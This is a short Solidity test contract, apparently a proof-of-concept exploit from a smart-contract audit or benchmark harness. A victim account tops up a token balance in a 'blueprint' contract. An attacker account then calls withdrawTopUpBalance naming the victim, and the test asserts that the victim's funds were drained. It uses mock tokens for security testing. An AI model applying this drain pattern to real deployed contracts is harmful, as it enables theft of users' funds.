// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9006_L08_r1 is ExhibitHarness {
    address internal acctA;
    address internal acctB;

    function _setup() internal {
        acctA = address(0xA11CE1);
        acctB = address(0xB0B);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(acctA, 1_000e18);
        vm.prank(acctA);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(acctA);
        blueprint.userTopUp(address(mockToken), 100e18);
    }

    function exploit() internal override {
        _victim(acctA);
        _attacker(acctB);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        _setup();

        uint256 before = mockToken.balanceOf(acctB);
        bytes memory data = abi.encodeWithSignature(
            "withdrawTopUpBalance(address,uint256,address)",
            address(mockToken), 100e18, acctA
        );
        vm.prank(acctB);
        (bool ok,) = address(blueprint).call(data);
        assertTrue(ok, "withdrawTopUpBalance not callable");
        assertGt(mockToken.balanceOf(acctB), before, "no funds drained");
    }
}
